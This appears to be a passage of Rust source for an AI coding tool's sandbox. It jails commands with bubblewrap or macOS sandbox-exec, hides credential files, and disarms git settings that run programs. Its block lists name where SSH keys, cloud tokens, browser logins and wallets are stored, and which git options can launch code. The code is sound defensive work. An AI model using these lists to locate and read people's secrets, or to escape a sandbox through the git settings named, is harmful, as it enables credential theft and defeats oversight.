//! bubblewrap jails, as the Python app builds them: the system read-only,
//! the working folder writable (or read-only, for commands that may only
//! look), a private /tmp, /run and /var/tmp (no D-Bus, docker or ssh-agent
//! sockets to escape through), credentials hidden, its own PID namespace,
//! and no network unless allowed. A repo's hooks and config are mounted
//! read-only, and whatever a jailed command did to git's program-running
//! settings anywhere under the folder is disarmed afterwards.

use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
#[cfg(not(target_os = "macos"))]
use std::sync::Mutex;
use std::sync::{Arc, OnceLock};
#[cfg(not(target_os = "macos"))]
use std::time::{Duration, Instant};

use chuck_tools::packages;

/// Per-folder access, as the window's /access sets it (settings.json
/// `folder_access`: folder → mode, else `access` for all of them; neither: full access).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Access {
    /// Nothing is asked, nothing is refused: not what could destroy data for
    /// good, not the files that hold your logins. Only ever chosen by you.
    NoLimits,
    /// Commands run as you, anywhere you can. Asked only: what nothing brings
    /// back, and reading your logins. The default.
    Full,
    /// Asks first: looking is free anywhere, the project folder is free to
    /// change (commands in it run jailed, the rest of your home hidden but
    /// for toolchains and build caches), and anything that changes the
    /// computer — software, services, files outside the folder, root — runs
    /// for real once you say yes.
    Guarded,
    /// Only this folder is writable; network allowed.
    SandboxNet,
    /// Only this folder is writable; no network.
    Sandbox,
    /// Nothing is run or changed in the folder; only looking.
    ReadOnly,
}

impl Access {
    pub fn parse(s: &str) -> Access {
        match s {
            "sandbox-net" => Access::SandboxNet,
            "sandbox" => Access::Sandbox,
            "readonly" => Access::ReadOnly,
            "full" => Access::Full,
            "nolimits" | "no-limits" => Access::NoLimits,
            // anything else: asks before it changes the computer
            _ => Access::Guarded,
        }
    }

    /// What Chuck may do where nothing was chosen.
    pub const DEFAULT: Access = Access::Full;

    /// Works without asking (but for what [`Access::Full`] says).
    pub fn full(self) -> bool {
        matches!(self, Access::Full | Access::NoLimits)
    }

    pub fn no_limits(self) -> bool {
        self == Access::NoLimits
    }

    /// As settings.json keeps it.
    pub fn key(self) -> &'static str {
        match self {
            Access::NoLimits => "nolimits",
            Access::Full => "full",
            Access::Guarded => "guarded",
            Access::SandboxNet => "sandbox-net",
            Access::Sandbox => "sandbox",
            Access::ReadOnly => "readonly",
        }
    }

    pub fn label(self) -> &'static str {
        match self {
            Access::NoLimits => "no limits",
            Access::Full => "full access",
            Access::Guarded => "asks first",
            Access::SandboxNet => "sandboxed",
            Access::Sandbox => "sandboxed, offline",
            Access::ReadOnly => "look only",
        }
    }
}

/// What a jailed command must never see: credentials, and Chuck's own
/// config (the API key). Hidden behind empty mounts.
pub const HIDE_DIRS: &[&str] = &[".ssh", ".gnupg", ".aws", ".kube", ".docker", ".password-store", ".config/gh",
    ".config/chucknorris", ".local/share/keyrings", ".config/gcloud", ".azure", ".config/rclone", ".config/glab-cli",
    // browser profiles: cookies and saved passwords are logins
    ".mozilla", ".config/BraveSoftware", ".config/chromium", ".config/google-chrome", ".thunderbird",
    ".config/microsoft-edge", ".config/vivaldi", ".config/opera", ".librewolf", ".floorp", ".waterfox", ".zen", ".config/zen",
    // …as Ubuntu and Flathub install them
    "snap/firefox", "snap/chromium", "snap/brave", "snap/thunderbird", ".var/app/org.mozilla.firefox", ".var/app/org.mozilla.Thunderbird", ".var/app/org.mozilla.thunderbird",
    ".var/app/com.google.Chrome", ".var/app/org.chromium.Chromium", ".var/app/com.brave.Browser", ".var/app/com.microsoft.Edge", ".var/app/com.vivaldi.Vivaldi",
    ".var/app/com.opera.Opera", ".var/app/io.gitlab.librewolf-community", ".var/app/app.zen_browser.zen",
    // passwords, keys and wallets
    ".local/share/kwalletd", ".config/Bitwarden", ".config/keepassxc", ".config/op", ".config/sops", ".config/age", ".bitcoin", ".electrum", ".config/solana", ".ethereum/keystore",
    // the logins of command-line tools
    ".config/doctl", ".config/hcloud", ".config/heroku", ".config/flyctl", ".fly", ".oci", ".config/github-copilot",
    // the same on a Mac
    #[cfg(target_os = "macos")] "Library/Keychains",
    #[cfg(target_os = "macos")] "Library/Cookies",
    #[cfg(target_os = "macos")] "Library/Safari",
    #[cfg(target_os = "macos")] "Library/Containers/com.apple.Safari",
    #[cfg(target_os = "macos")] "Library/Messages",
    #[cfg(target_os = "macos")] "Library/Application Support/Google/Chrome",
    #[cfg(target_os = "macos")] "Library/Application Support/Chromium",
    #[cfg(target_os = "macos")] "Library/Application Support/BraveSoftware",
    #[cfg(target_os = "macos")] "Library/Application Support/Microsoft Edge",
    #[cfg(target_os = "macos")] "Library/Application Support/Vivaldi",
    #[cfg(target_os = "macos")] "Library/Application Support/com.operasoftware.Opera",
    #[cfg(target_os = "macos")] "Library/Application Support/Arc",
    #[cfg(target_os = "macos")] "Library/Application Support/Firefox",
    #[cfg(target_os = "macos")] "Library/Thunderbird",
    #[cfg(target_os = "macos")] "Library/Application Support/Bitwarden",
    #[cfg(target_os = "macos")] "Library/Application Support/1Password",
    #[cfg(target_os = "macos")] "Library/Application Support/Bitcoin",
    #[cfg(target_os = "macos")] "Library/Application Support/Electrum",
    #[cfg(target_os = "macos")] "Library/Ethereum",
    // Chuck's own browser, signed in where the user signed it in
    ".local/share/chucknorris/browser"];
/// Single files that hold tokens: shown as empty.
/// Some sit inside folders a build needs (cargo's registry token in ~/.cargo,
/// git's credential store, Maven's and Gradle's publishing passwords).
pub const HIDE_FILES: &[&str] = &[".netrc", ".git-credentials", ".pypirc", ".npmrc", ".pgpass", ".my.cnf",
    ".config/hub", ".config/git/credentials", ".cargo/credentials", ".cargo/credentials.toml", ".vault-token",
    ".m2/settings.xml", ".m2/settings-security.xml", ".gradle/gradle.properties", ".config/pip/pip.conf",
    ".pip/pip.conf", ".gem/credentials", ".terraform.d/credentials.tfrc.json", ".config/containers/auth.json", ".cache/huggingface/token",
    ".huggingface/token", ".codex/auth.json", ".claude/.credentials.json", ".gemini/oauth_creds.json", ".local/share/opencode/auth.json"];

/// Toolchains under your home a jailed build needs to read (compilers,
/// SDKs, version managers).
pub const TOOLCHAIN_DIRS: &[&str] = &[".cargo", ".rustup", ".local/bin", ".local/lib", ".local/share/pnpm", ".nvm",
    ".pyenv", ".rbenv", ".sdkman", ".deno", ".bun", ".volta", ".nimble", ".ghcup", ".elan", ".juliaup", "go/bin",
    "go/pkg", ".jdks", ".java", "Android/Sdk", "android-sdk", ".dotnet", "flutter", ".pub-cache", ".zig",
    // who you are to git, and your tools' own settings (never credentials: those stay hidden)
    ".gitconfig", ".config/git", ".gitignore_global", ".editorconfig"];
/// Build caches a jailed build writes (downloads, compiled dependencies,
/// emulators' disks): reused, never your documents.
pub const CACHE_DIRS: &[&str] = &[".cache", ".gradle", ".m2", ".ivy2", ".sbt", ".npm", ".yarn", ".android", ".konan",
    ".cargo/registry", ".cargo/git", ".local/share/pnpm/store", ".nuget", ".cache/go-build", "go/pkg/mod", ".expo",
    ".config/configstore"];

pub fn home() -> PathBuf {
    std::env::var_os("HOME").map(PathBuf::from).unwrap_or_else(|| PathBuf::from("/"))
}

fn real(p: &Path) -> PathBuf {
    p.canonicalize().unwrap_or_else(|_| p.to_path_buf())
}

/// A public key, the names of other computers, the ones one has been to: no login.
pub(crate) fn for_everybody(p: &Path) -> bool {
    p.extension().is_some_and(|x| x == "pub") || p.ends_with(".ssh/known_hosts") || p.ends_with(".ssh/config")
}

/// Is `p` a credential the jail hides (~/.ssh, the API key, …)? Chuck's own
/// read and grep run outside any jail, so in a restricted folder they refuse
/// these too, or the model could read what its commands can't.
pub fn secret_path(p: &Path) -> bool {
    let rp = real(p);
    let h = home();
    if for_everybody(&rp) {
        return false;
    }
    HIDE_DIRS.iter().chain(HIDE_FILES).any(|rel| {
        let s = real(&h.join(rel));
        rp == s || rp.starts_with(&s)
    })
}

/// Logins that tools keep in plain settings, and that work with them reads all the time.
const TOOLS: &[&str] = &[".aws", ".kube", ".docker", ".config/gh", ".config/chucknorris", ".config/gcloud", ".azure", ".config/rclone", ".config/glab-cli",
    ".config/doctl", ".config/hcloud", ".config/heroku", ".config/flyctl", ".fly", ".oci", ".config/github-copilot"];

/// Is it what a person keeps locked away: a private key, a password store, a browser's logins, a wallet? (Not a tool's
/// settings with a token in them, nor what lies beside the keys: `~/.ssh/config`, a public one.)
pub fn jewel(p: &Path) -> bool {
    let (rp, h) = (real(p), home());
    let under = |rel: &str| rp.starts_with(real(&h.join(rel)));
    let beside = under(".ssh") && rp.file_name().is_some_and(|n| { let n = n.to_string_lossy(); n.ends_with(".pub") || n.starts_with("known_hosts") || matches!(&*n, "config" | "authorized_keys" | "config.d") });
    secret_path(p) && !beside && !TOOLS.iter().chain(HIDE_FILES).any(|rel| under(rel))
}

/// The first credential inside the folder `p` (`~`, `~/.config`): who copies it away copies that, too.
pub fn holds_secret(p: &Path) -> Option<PathBuf> {
    let (rp, h) = (real(p), home());
    HIDE_DIRS.iter().chain(HIDE_FILES).map(|rel| real(&h.join(rel))).find(|s| s.starts_with(&rp) && s.exists())
}

/// Does a word with `*`, `?` or `[…]` in it reach a credential (`~/.s*/id*`)? Only where some of its name is
/// said: `~/.*` and `~/.config/*` are how everything is looked through, and name nothing.
pub(crate) fn glob_reaches_secret(word: &Path) -> bool {
    let names = |p: &Path| p.components().map(|c| c.as_os_str().to_string_lossy().into_owned()).collect::<Vec<_>>();
    let w = names(word);
    let fits = |pat: &str, name: &str| if !pat.contains(['*', '?', '[']) { pat == name } else {
        let open = pat.split(['*', '?']).any(|p| p.contains('['));
        let rx: String = pat.chars().map(|c| match c { '*' => ".*".into(), '?' => ".".into(), '[' | ']' | '-' if open => c.to_string(), c => regex::escape(&c.to_string()) }).collect();
        pat.chars().any(char::is_alphanumeric) && regex::Regex::new(&format!("^{rx}$")).is_ok_and(|r| r.is_match(name))
    };
    let h = home();
    HIDE_DIRS.iter().chain(HIDE_FILES).any(|rel| {
        let s = names(&h.join(rel));
        w.len() >= s.len() && w.iter().zip(&s).all(|(p, n)| fits(p, n))
    })
}

/// The bubblewrap binary, when it is there and can make a sandbox.
pub fn bwrap() -> Option<PathBuf> {
    jail_here().ok()
}

/// Why commands can't be kept inside a folder on this computer.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum NoJail {
    /// bubblewrap isn't installed.
    Missing,
    /// It is, and AppArmor forbids it what it needs: Ubuntu 24.04 and what is built on it.
    AppArmor,
    /// It is, and this setting of the kernel forbids it, unless it has this value.
    Kernel(&'static str, &'static str),
    /// It is, and it can't: in a container, for example.
    Unable,
}

impl NoJail {
    /// "bubblewrap is missing"
    pub fn why(&self) -> &'static str {
        match self {
            NoJail::Missing if cfg!(target_os = "macos") => "this Mac's own sandbox (sandbox-exec) doesn't work",
            NoJail::Missing => "bubblewrap is missing",
            NoJail::AppArmor | NoJail::Kernel(..) => "this system forbids bubblewrap to make sandboxes",
            NoJail::Unable => "bubblewrap can't make a sandbox here (in a container it often can't)",
        }
    }

    /// What puts it right, as a sentence without its full stop. (Only for bubblewrap: every other program stays forbidden it.)
    pub fn fix(&self) -> String {
        match self {
            NoJail::Missing if cfg!(target_os = "macos") => "There is nothing to install for it: with `chuck access ask` he asks before anything is changed".into(),
            NoJail::Missing => packages::how("bubblewrap").replacen("install", "Install", 1),
            NoJail::AppArmor => format!("Allow it, for bubblewrap only, with Ubuntu's own rule: `{ALLOW}`"),
            NoJail::Kernel(name, value) => format!("Allow it: `echo {name}={value} | sudo tee /etc/sysctl.d/60-bubblewrap.conf && sudo sysctl --system`"),
            NoJail::Unable => "It needs what the kernel calls user namespaces".into(),
        }
    }
}

/// Ubuntu 24.04 has the rule and leaves it out; later ones have it in.
const ALLOW: &str = "sudo sh -c 'apt-get install -y apparmor-profiles && cp /usr/share/apparmor/extra-profiles/bwrap-userns-restrict /etc/apparmor.d/ \
    && apparmor_parser -r /etc/apparmor.d/bwrap-userns-restrict'";

/// The bubblewrap that works here, or what stands in its way. Tried once; where
/// it doesn't work it is looked at again now and then, as that can be put right.
#[cfg(target_os = "macos")]
pub fn jail_here() -> Result<PathBuf, NoJail> {
    // (every Mac has it: that it does what it says is tried once)
    static KNOWN: OnceLock<bool> = OnceLock::new();
    let p = Path::new(SEATBELT);
    let works = KNOWN.get_or_init(|| {
        let go = |rule: &str| Command::new(p).args(["-p", rule, "/usr/bin/true"]).stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success());
        go("(version 1)(allow default)(deny file-write*)") && !go("(version 1)(allow default)(deny process-exec (literal \"/usr/bin/true\"))")
    });
    if *works { Ok(p.to_path_buf()) } else { Err(NoJail::Missing) }
}

#[cfg(not(target_os = "macos"))]
pub fn jail_here() -> Result<PathBuf, NoJail> {
    static KNOWN: Mutex<Option<(Result<PathBuf, NoJail>, Instant)>> = Mutex::new(None);
    let mut known = KNOWN.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((k, _)) = known.as_ref().filter(|(k, at)| k.is_ok() || at.elapsed() < Duration::from_secs(15)) {
        return k.clone();
    }
    let found = std::env::var_os("PATH").and_then(|path| std::env::split_paths(&path).map(|d| d.join("bwrap")).find(|p| p.is_file()));
    let k = match found {
        None => Err(NoJail::Missing),
        // (twice: a computer that is out of breath can refuse the first)
        Some(b) if makes_one(&b) || { std::thread::sleep(Duration::from_millis(60)); makes_one(&b) } => Ok(b),
        Some(_) => Err(forbidden_by(|p| std::fs::read_to_string(p).ok())),
    };
    *known = Some((k.clone(), Instant::now()));
    k
}

/// Can it make a sandbox with all that Chuck's have?
#[cfg_attr(target_os = "macos", allow(dead_code))]
fn makes_one(bwrap: &Path) -> bool {
    Command::new(bwrap).args(["--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--tmpfs", "/tmp", "--unshare-pid", "--unshare-net", "--die-with-parent", "true"])
        .stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success())
}

#[cfg_attr(target_os = "macos", allow(dead_code))]
fn forbidden_by(setting: impl Fn(&str) -> Option<String>) -> NoJail {
    let is = |p: &str, v: &str| setting(p).is_some_and(|x| x.trim() == v);
    if is("/proc/sys/kernel/apparmor_restrict_unprivileged_userns", "1") {
        NoJail::AppArmor
    } else if is("/proc/sys/kernel/unprivileged_userns_clone", "0") {
        NoJail::Kernel("kernel.unprivileged_userns_clone", "1")
    } else if is("/proc/sys/user/max_user_namespaces", "0") {
        NoJail::Kernel("user.max_user_namespaces", "15000")
    } else {
        NoJail::Unable
    }
}

/// The sandbox that every Mac has.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
const SEATBELT: &str = "/usr/bin/sandbox-exec";

/// Where package managers keep their caches inside a jail (writable, shared
/// between runs, so a build doesn't download the world every time).
pub fn default_cache() -> PathBuf {
    home().join(".local").join("share").join("chucknorris").join("sandbox-cache")
}

#[derive(Clone, Debug)]
pub struct Jail {
    /// The folder the command works in.
    pub root: PathBuf,
    /// May it change the folder?
    pub write: bool,
    pub net: bool,
    /// Other folders it may write (Chuck's own output folders).
    pub writable: Vec<PathBuf>,
    pub cache: Option<PathBuf>,
    /// Paths under the private /run shown read-only (a daemon reads the journal).
    pub extra_ro: Vec<PathBuf>,
    /// A process meant to outlive one step (a language server) must not die
    /// with the thread that started it.
    pub persistent: bool,
    /// Hide your home folder but for the working folder, your toolchains and
    /// build caches (the "ask outside the folder" mode).
    pub hide_home: bool,
    /// What a command starts in the background (a server, an emulator) may
    /// outlive it for the next command to use. Without this the jail has
    /// its own process namespace and everything in it ends with the command.
    /// Either way, quitting Chuck ends it.
    pub keep_background: bool,
    /// The computer as it really is — its services, devices, mounts and
    /// temporary files — with every file of it read-only (for commands
    /// checked to only look).
    pub looking: bool,
}

impl Jail {
    pub fn new(root: &Path) -> Jail {
        Jail { root: root.to_path_buf(), write: true, net: true, writable: Vec::new(), cache: Some(default_cache()),
               extra_ro: Vec::new(), persistent: false, hide_home: false, keep_background: false, looking: false }
    }

    /// Background processes may outlive the command (the lead's commands).
    pub fn keep_background(mut self) -> Jail {
        self.keep_background = true;
        self
    }

    /// The whole computer, read-only.
    pub fn look(root: &Path) -> Jail {
        Jail { looking: true, write: false, keep_background: true, ..Jail::new(root) }
    }

    /// Only the folder (and what was allowed): the rest of home hidden.
    pub fn guarded(mut self) -> Jail {
        self.hide_home = true;
        self
    }

    /// Also writable: paths the user allowed outside the folder.
    pub fn allow(mut self, paths: &[PathBuf]) -> Jail {
        self.writable.extend(paths.iter().cloned());
        self
    }

    /// Shown read-only at their own paths.
    pub fn lend(mut self, paths: &[PathBuf]) -> Jail {
        self.extra_ro.extend(paths.iter().cloned());
        self
    }

    pub fn read_only(mut self) -> Jail {
        self.write = false;
        self
    }

    pub fn offline(mut self) -> Jail {
        self.net = false;
        self
    }

    /// The bubblewrap argv around `inner`.
    pub fn argv(&self, bwrap: &Path, inner: &[String]) -> Vec<String> {
        let s = |p: &Path| p.display().to_string();
        let start: &[&str] = if self.looking {
            &["--ro-bind", "/", "/", "--dev-bind", "/dev", "/dev", "--proc", "/proc", "--new-session"]
        } else {
            &["--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--tmpfs", "/tmp", "--tmpfs", "/var/tmp",
              "--tmpfs", "/run", "--new-session"]
        };
        let mut a: Vec<String> = std::iter::once(s(bwrap)).chain(start.iter().map(|x| x.to_string())).collect();
        if !self.keep_background {
            a.push("--unshare-pid".into());
        }
        if !self.persistent {
            a.push("--die-with-parent".into());
        }
        // emulators and VMs need KVM, GPU-using builds the render nodes: devices, not files
        for d in ["/dev/kvm", "/dev/dri"] {
            if !self.looking && Path::new(d).exists() {
                a.extend(["--dev-bind".into(), d.into(), d.into()]);
            }
        }
        // DNS: resolv.conf usually points into /run
        if let Ok(rc) = Path::new("/etc/resolv.conf").canonicalize() {
            if !self.looking && rc.starts_with("/run/") && rc.exists() {
                a.extend(["--ro-bind".into(), s(&rc), s(&rc)]);
            }
        }
        // (a command that only looks may ask the session's services what is running)
        let sockets: &[&str] = if self.looking { &["SSH_AUTH_SOCK", "GPG_AGENT_INFO"] } else {
            &["DBUS_SESSION_BUS_ADDRESS", "SSH_AUTH_SOCK", "GPG_AGENT_INFO", "DISPLAY", "WAYLAND_DISPLAY", "XAUTHORITY"]
        };
        for var in sockets {
            a.extend(["--unsetenv".into(), var.to_string()]);
        }
        let cache = self.cache.as_ref().filter(|c| std::fs::create_dir_all(c).is_ok());
        let h = home();
        if self.hide_home && h.is_dir() && h != Path::new("/") {
            // home goes first, so the folder and what's allowed are mounted back over it
            a.extend(["--tmpfs".into(), s(&h)]);
            for rel in TOOLCHAIN_DIRS {
                let p = h.join(rel);
                if p.exists() {
                    a.extend(["--ro-bind".into(), s(&p), s(&p)]);
                }
            }
            for rel in CACHE_DIRS {
                let p = h.join(rel);
                if p.exists() {
                    a.extend(["--bind".into(), s(&p), s(&p)]);
                }
            }
        }
        let mut binds: Vec<(PathBuf, bool)> = vec![(self.root.clone(), self.write)];
        binds.extend(self.writable.iter().map(|w| (w.clone(), true)));
        if let Some(c) = cache {
            binds.push((c.clone(), true));
        }
        for (b, rw) in &binds {
            if b.exists() {
                a.extend([if *rw { "--bind" } else { "--ro-bind" }.into(), s(b), s(b)]);
            }
        }
        // credentials are hidden AFTER the binds: bwrap mounts in order, so a
        // working folder of ~ bound earlier can't bring ~/.ssh back
        let mut hidden = Vec::new();
        for rel in HIDE_DIRS {
            let p = h.join(rel);
            if p.is_dir() {
                a.extend(["--tmpfs".into(), s(&p)]);
                // (a public key is there to be read: "no such file" would have a new one made in its place)
                for e in std::fs::read_dir(&p).into_iter().flatten().flatten().filter(|_| *rel == ".ssh").map(|e| e.path()) {
                    if e.is_file() && for_everybody(&real(&e)) {
                        a.extend(["--ro-bind".into(), s(&e), s(&e)]);
                    }
                }
                hidden.push(p);
            }
        }
        for rel in HIDE_FILES {
            let p = h.join(rel);
            if p.is_file() {
                a.extend(["--ro-bind".into(), "/dev/null".into(), s(&p)]);
            }
        }
        // a repo's hooks and config run OUTSIDE the jail the next time you use
        // git there: code inside may change the project, never what git runs
        for (b, rw) in &binds {
            if !rw {
                continue;
            }
            // a linked .git is read-only already, and bwrap
            // can't mount anything through a link
            if b.join(".git").is_symlink() {
                continue;
            }
            for sub in [".git/hooks", ".git/config"] {
                let gp = b.join(sub);
                if gp.exists() && !gp.is_symlink() {
                    a.extend(["--ro-bind".into(), s(&gp), s(&gp)]);
                }
            }
        }
        // Chuck's own folders that live under a hidden one come back
        for (b, rw) in binds.iter().skip(1) {
            if b.exists() && hidden.iter().any(|hd| b.starts_with(hd)) {
                a.extend([if *rw { "--bind" } else { "--ro-bind" }.into(), s(b), s(b)]);
            }
        }
        if let Some(c) = cache.filter(|_| self.looking) {
            // somewhere for a tool's scratch: everything else is read-only
            let t = c.join("tmp");
            let _ = std::fs::create_dir_all(&t);
            a.extend(["--setenv".into(), "TMPDIR".into(), s(&t)]);
        }
        if let Some(c) = cache.filter(|_| !self.looking) {
            for (var, sub) in [("XDG_CACHE_HOME", ""), ("npm_config_cache", "npm"), ("PIP_CACHE_DIR", "pip"),
                               ("CARGO_HOME", "cargo"), ("GOCACHE", "go-build"), ("GOMODCACHE", "go-mod"),
                               ("YARN_CACHE_FOLDER", "yarn"), ("BUN_INSTALL_CACHE_DIR", "bun")] {
                let p = if sub.is_empty() { c.clone() } else { c.join(sub) };
                a.extend(["--setenv".into(), var.into(), s(&p)]);
            }
        }
        for x in &self.extra_ro {
            if x.exists() {
                a.extend(["--ro-bind".into(), s(x), s(x)]);
            }
        }
        if !self.net {
            a.push("--unshare-net".into());
        }
        a.push("--".into());
        a.extend(inner.iter().cloned());
        a
    }

    /// The same on a Mac: rules for its own sandbox. Of those that fit, the last one counts, so they stand in the order in which
    /// the other one mounts: what is allowed, then what is hidden all the same, then what comes back.
    pub fn rules(&self) -> String {
        let q = |p: &Path| format!("\"{}\"", real(p).display().to_string().replace('\\', "\\\\").replace('"', "\\\""));
        let sub = |p: &Path| format!("(subpath {})", q(p));
        let lit = |p: &Path| format!("(literal {})", q(p));
        let mut a = vec!["(version 1)".to_string(), "(allow default)".into(), "(deny file-write*)".into(),
            "(allow file-write* (subpath \"/dev/fd\") (regex #\"^/dev/(null|zero|tty.*|pty.*|ptmx|dtracehelper|random|urandom|stdin|stdout|stderr)$\"))".into(),
            // (whatever another program does for a command, it does outside: none is started or told to)
            "(deny appleevent-send)".into(), "(deny job-creation)".into(),
            format!("(deny process-exec* {})", ["/usr/bin/open", "/usr/bin/osascript", "/bin/launchctl", "/usr/bin/security", "/usr/bin/at", "/usr/bin/crontab", "/usr/bin/sudo", "/usr/bin/su", "/usr/bin/automator", "/usr/bin/shortcuts"]
                .iter().map(|p| format!("(literal \"{p}\")")).collect::<Vec<_>>().join(" ")),
            "(deny mach-lookup (global-name \"com.apple.coreservices.launchservicesd\") (global-name \"com.apple.coreservices.appleevents\"))".into()];
        let h = home();
        let cache = self.cache.as_ref().filter(|c| std::fs::create_dir_all(c.join("tmp")).is_ok());
        let mut binds: Vec<(PathBuf, bool)> = vec![(self.root.clone(), self.write)];
        binds.extend(self.writable.iter().map(|w| (w.clone(), true)));
        if let Some(c) = cache { binds.push((c.clone(), true)) }
        if self.hide_home && h.is_dir() && h != Path::new("/") {
            a.push(format!("(deny file-read* {})", sub(&h)));
            let mut there: Vec<PathBuf> = TOOLCHAIN_DIRS.iter().map(|d| h.join(d)).filter(|p| p.exists()).collect();
            there.extend(self.extra_ro.iter().cloned());
            let caches: Vec<PathBuf> = CACHE_DIRS.iter().map(|d| h.join(d)).filter(|p| p.exists()).collect();
            // (the way there: that a folder is one, not what is in it)
            let way: std::collections::BTreeSet<PathBuf> = there.iter().chain(&caches).chain(binds.iter().map(|b| &b.0)).flat_map(|p| real(p).ancestors().map(Path::to_path_buf).collect::<Vec<_>>()).filter(|p| p.starts_with(real(&h))).collect();
            a.push(format!("(allow file-read-metadata {} {})", lit(&h), way.iter().map(|p| lit(p)).collect::<Vec<_>>().join(" ")));
            a.extend(there.iter().map(|p| format!("(allow file-read* {})", sub(p))));
            a.extend(caches.iter().map(|p| format!("(allow file-read* file-write* {})", sub(p))));
        }
        for (b, rw) in binds.iter().filter(|b| b.0.exists()) {
            a.push(format!("(allow file-read* {})", sub(b)));
            if *rw { a.push(format!("(allow file-write* {})", sub(b))) }
        }
        if !self.looking { a.push("(allow file-write* (subpath \"/private/tmp\") (subpath \"/private/var/tmp\"))".into()) }
        let mut hidden = Vec::new();
        for rel in HIDE_DIRS {
            let p = h.join(rel);
            if p.is_dir() {
                a.push(format!("(deny file-read* file-write* {})", sub(&p)));
                for e in std::fs::read_dir(&p).into_iter().flatten().flatten().filter(|_| *rel == ".ssh").map(|e| e.path()) {
                    if e.is_file() && for_everybody(&real(&e)) { a.push(format!("(allow file-read* {})", lit(&e))) }
                }
                hidden.push(p);
            }
        }
        a.extend(HIDE_FILES.iter().map(|f| h.join(f)).filter(|p| p.is_file()).map(|p| format!("(deny file-read* file-write* {})", lit(&p))));
        for (b, _) in binds.iter().filter(|b| b.1) {
            let git = b.join(".git");
            if git.is_symlink() || !git.exists() { continue }
            // (nor is it moved away, and another one put in its place)
            a.push(format!("(deny file-write* {} {})", sub(&git.join("hooks")), lit(&git.join("config"))));
            a.push(format!("(deny file-write-unlink {})", lit(&git)));
        }
        for (b, rw) in binds.iter().skip(1).filter(|(b, _)| b.exists() && hidden.iter().any(|hd| b.starts_with(hd))) {
            a.push(format!("(allow file-read* {}{})", if *rw { "file-write* " } else { "" }, sub(b)));
        }
        if !self.net {
            // (this computer itself can be reached: a server that is tried out runs in here, too)
            a.push("(deny network*)".into());
            // (each way by itself: what goes out has no address of its own yet, and would fit "from this computer")
            a.push("(allow network-bind (local ip \"localhost:*\"))".into());
            a.push("(allow network-inbound (local ip \"localhost:*\"))".into());
            a.push("(allow network-outbound (remote ip \"localhost:*\"))".into());
            a.push("(allow network* (local unix-socket) (remote unix-socket))".into());
        }
        a.join("\n")
    }

    /// The command line around `inner`, on a Mac.
    pub fn seatbelt(&self, program: &Path, inner: &[String]) -> Vec<String> {
        let s = |p: &Path| p.display().to_string();
        let mut a: Vec<String> = vec![s(program), "-p".into(), self.rules(), "/usr/bin/env".into(), "-u".into(), "SSH_AUTH_SOCK".into()];
        if let Some(c) = self.cache.as_ref().filter(|c| c.is_dir()) {
            a.push(format!("TMPDIR={}", s(&c.join("tmp"))));
            if !self.looking {
                for (var, sub) in [("XDG_CACHE_HOME", ""), ("npm_config_cache", "npm"), ("PIP_CACHE_DIR", "pip"), ("CARGO_HOME", "cargo"), ("GOCACHE", "go-build"), ("GOMODCACHE", "go-mod"), ("YARN_CACHE_FOLDER", "yarn"), ("BUN_INSTALL_CACHE_DIR", "bun")] {
                    a.push(format!("{var}={}", if sub.is_empty() { s(c) } else { s(&c.join(sub)) }));
                }
            }
        }
        a.extend(inner.iter().cloned());
        a
    }

    /// A runner wrap for chuck-tools: every command in this jail, or none at
    /// all when bubblewrap is missing (a jailed folder never runs unjailed).
    pub fn wrap(self) -> chuck_tools::Wrap {
        Arc::new(move |argv: Vec<String>| bwrap().map(|b| if cfg!(target_os = "macos") { self.seatbelt(&b, &argv) } else { self.argv(&b, &argv) }))
    }
}

/// git settings that make git run a program: switched off in a config a
/// jailed command wrote (they'd run unconfined in your next git command).
fn git_runs() -> &'static regex::Regex {
    static R: OnceLock<regex::Regex> = OnceLock::new();
    // allow: protocol.ext.allow lets an ext:: remote run a command; smtpserver may name a program;
    // vcs picks a remote helper program
    R.get_or_init(|| regex::Regex::new(concat!(r"(?im)^(\s*)((?:fsmonitor|hookspath|sshcommand|pager|editor|askpass|",
        r"textconv|clean|smudge|process|helper|program|gitproxy|external|driver|cmd|path|uploadpack|receivepack|",
        r"uploadarchive|allow|smtpserver|vcs)\s*=",
        r"|[\w.-]+\s*=\s*!)")).unwrap())
}

const GIT_SCAN_SKIP: &[&str] = &["node_modules", ".venv", "venv", "__pycache__", "target", "dist", "build", ".cache",
    ".mypy_cache", ".pytest_cache", ".tox", ".next", ".gradle"];

/// Every repo's .git under root (a project may hold nested repos), without
/// wandering into dependency folders.
fn git_dirs(root: &Path, limit: usize) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let mut it = walkdir::WalkDir::new(root).follow_links(false).into_iter();
    let mut seen = 0;
    while let Some(e) = it.next() {
        let Ok(e) = e else { continue };
        if !e.file_type().is_dir() {
            continue;
        }
        seen += 1;
        if seen > limit {
            break;
        }
        let n = e.file_name().to_string_lossy();
        if n == ".git" {
            out.push(e.path().to_path_buf());
            it.skip_current_dir();
        } else if e.depth() > 0 && GIT_SCAN_SKIP.contains(&n.as_ref()) {
            it.skip_current_dir();
        }
    }
    // a `.git` FILE ("gitdir: <path>") makes another folder the repo: one under root counts too
    let mut it = walkdir::WalkDir::new(root).follow_links(false).into_iter();
    let mut seen = 0;
    while let Some(Ok(e)) = it.next() {
        seen += 1;
        if seen > limit * 4 {
            break;
        }
        if e.file_type().is_dir() && e.depth() > 0 && GIT_SCAN_SKIP.contains(&e.file_name().to_string_lossy().as_ref()) {
            it.skip_current_dir();
            continue;
        }
        if e.file_type().is_file() && e.file_name() == ".git" {
            let Ok(text) = std::fs::read_to_string(e.path()) else { continue };
            let Some(to) = text.lines().find_map(|l| l.trim().strip_prefix("gitdir:")).map(str::trim) else { continue };
            let dir = e.path().parent().unwrap_or(root).join(to);
            if let Ok(real) = dir.canonicalize() {
                if real.starts_with(root.canonicalize().unwrap_or_else(|_| root.to_path_buf())) && !out.contains(&real) {
                    out.push(real);
                }
            }
        }
    }
    out
}

/// ctime, not mtime: a process can backdate mtime (touch -d), not ctime.
fn changed_since(p: &Path, since: i64) -> bool {
    use std::os::unix::fs::MetadataExt;
